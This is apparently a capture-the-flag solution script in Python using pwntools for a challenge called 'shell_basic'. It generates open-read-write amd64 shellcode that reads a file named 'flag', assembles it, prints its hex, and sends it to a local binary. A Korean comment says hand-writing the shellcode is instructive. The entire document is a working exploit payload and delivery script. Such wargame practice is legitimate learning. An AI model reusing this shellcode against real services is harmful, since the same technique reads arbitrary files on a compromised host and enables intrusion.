from pwn import *

def main():
    context.arch = 'amd64'
    path = "flag" 

    shellcode = shellcraft.open(path)
    shellcode += shellcraft.read("rax", "rsp", 1000)
    shellcode += shellcraft.write(1, "rsp", "rax")
    shellcode += shellcraft.exit(0)

    payload = asm(shellcode)
    print("------HEX------")
    print(payload.hex())

    p = process('./shell_basic/shell_basic')

    p.sendafter(b"shellcode: ", payload)

    try:
        flag = p.recvall(timeout=5)
        print(f"\n[+] Flag: {flag.decode()}")
    except Exception as e:
        print(f"\n[-] Error: {e}")


    # 간단한 답이지만 shellcode 작성이 도움됌 직접 작성 -> orw shellcode 작성
    # orw.asm에 작성

if __name__ == "__main__":
    main()